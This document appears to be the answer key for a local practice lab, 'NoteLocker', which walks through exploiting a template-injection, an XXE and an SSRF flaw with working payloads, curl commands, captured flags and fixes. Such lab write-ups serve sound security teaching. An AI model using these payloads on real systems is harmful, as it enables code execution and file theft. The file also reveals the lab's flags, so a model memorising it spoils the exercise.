# NoteLocker — Solution

> Locked until every bug is found (or you give up). Unlock with
> `bountylab solution notelocker`.

Start with `bountylab start notelocker` and open `http://127.0.0.1:18087`.
Accounts: `alice@test.local / Alice#2026`, `bob@test.local / Bob#2026`.

---

## 1. `ssti-greeting` (critical, CWE-1336, 500 points)

**Root cause:** `POST /api/greeting` renders the submitted string as a Jinja
template: `Template(source).render(name="friend")`.

1. Prove evaluation:

```powershell
'{"template":"{{ 7*7 }}"}' | Set-Content -Encoding ascii t.json
curl.exe -s -X POST http://127.0.0.1:18087/api/greeting -H "Content-Type: application/json" --data-binary "@t.json"
```

2. Reach the OS through Jinja's globals:

```powershell
'{"template":"{{ cycler.__init__.__globals__.os.popen(''cat /app/secret/ssti-flag.txt'').read() }}"}' | Set-Content -Encoding ascii t.json
curl.exe -s -X POST http://127.0.0.1:18087/api/greeting -H "Content-Type: application/json" --data-binary "@t.json"
```

```
FLAG{sst1_r3nd3rs_t0_c0d3}
```

**Fix:** never render user input as a template; pass it as a *variable*
(`Template("Hello {{ name }}").render(name=user_input)`) or use a plain
string formatter, and run the app without access to its secrets.

---

## 2. `xxe-import` (high, CWE-611, 400 points)

**Root cause:** `lxml` parses the uploaded XML with
`resolve_entities=True, load_dtd=True`.

```powershell
@'
<?xml version="1.0"?>
<!DOCTYPE note [<!ENTITY xxe SYSTEM "file:///app/secret/xxe-flag.txt">]>
<note><title>leak</title><body>&xxe;</body></note>
'@ | Set-Content -Encoding ascii x.xml
curl.exe -s -X POST http://127.0.0.1:18087/api/import -H "Content-Type: application/xml" --data-binary "@x.xml"
```

```
FLAG{xxe_r34ds_l0c4l_f1l3s}
```

**Fix:** parse with `resolve_entities=False, no_network=True,
load_dtd=False` (or defusedxml), and reject DOCTYPEs.

---

## 3. `ssrf-preview` (high, CWE-918, 400 points)

**Root cause:** `/api/preview` calls `requests.get(url)` on any http(s) URL.
An internal admin service listens on `127.0.0.1:9001` inside the container.

```powershell
curl.exe -s "http://127.0.0.1:18087/api/preview?url=http://127.0.0.1:9001/internal/flag"
```

```
FLAG{ssrf_h1ts_th3_1nt3rn4l_s3rv1c3}
```

**Fix:** allow-list hosts, resolve and refuse loopback/private/link-local
ranges, disable redirects to them, and don't return raw response bodies.

---

## Flags

Submit each with `bountylab submit notelocker <flag>`.
